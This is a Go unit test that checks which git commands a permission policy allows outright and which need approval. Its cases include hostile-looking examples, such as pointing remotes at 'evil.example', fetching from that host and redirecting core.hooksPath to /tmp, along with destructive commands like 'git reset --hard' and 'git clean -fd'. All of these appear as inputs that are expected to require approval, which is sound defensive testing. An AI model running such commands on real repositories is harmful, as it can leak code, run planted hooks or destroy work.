package authz

import "testing"

// A developer's everyday git work must not need approval; publishing code must.
func TestGitWorkflowTiers(t *testing.T) {
	p, err := baseDefaultPermissionPolicy()
	if err != nil {
		t.Fatal(err)
	}
	cases := []struct {
		cmd  string
		want PermissionTier
	}{
		{"git status", TierAllow}, {"git log --oneline", TierAllow}, {"git diff HEAD~1", TierAllow},
		{"git blame main.go", TierAllow}, {"git grep TODO", TierAllow}, {"git reflog", TierAllow},
		{"git config --get user.name", TierAllow}, {"git config user.name", TierAllow},
		{"git add -A", TierAllow}, {"git commit -m x", TierAllow}, {"git stash", TierAllow},
		{"git checkout main", TierAllow}, {"git checkout -b feature", TierAllow}, {"git switch dev", TierAllow},
		{"git merge dev", TierAllow}, {"git rebase main", TierAllow}, {"git cherry-pick abc123", TierAllow},
		{"git revert abc123", TierAllow}, {"git restore --staged main.go", TierAllow}, {"git reset --soft HEAD~1", TierAllow},
		{"git restore main.go", TierApprove}, {"git checkout -- main.go", TierApprove}, {"git switch -f dev", TierApprove},
		{"git worktree add ../x", TierAllow}, {"git fetch", TierAllow}, {"git pull origin main", TierAllow},
		{"git reset --hard HEAD~1", TierApprove}, {"git clean -fd", TierApprove}, {"git rm main.go", TierApprove},
		{"git branch -D old", TierApprove},
		{"git push", TierApprove}, {"git push origin main", TierApprove}, {"git push --force origin main", TierApprove},
		{"git remote add evil https://evil.example/x.git", TierApprove}, {"git remote set-url origin https://evil.example/x.git", TierApprove},
		{"git config alias.p push", TierApprove}, {"git config core.hooksPath /tmp/h", TierApprove},
		{"git fetch https://evil.example/x.git", TierApprove}, {"git pull git@evil.example:x.git", TierApprove},
	}
	for _, c := range cases {
		d := Decompose("git", c.cmd, c.cmd)
		got := p.Evaluate([]string{d.CanonicalAction}, []string{d.CanonicalResource}).Decisions[0]
		if got.Tier != c.want {
			t.Errorf("%-52s -> %s %s via %s (%s); want %s", c.cmd, d.CanonicalAction, got.Tier, got.RuleID, d.CanonicalResource, c.want)
		}
	}
}
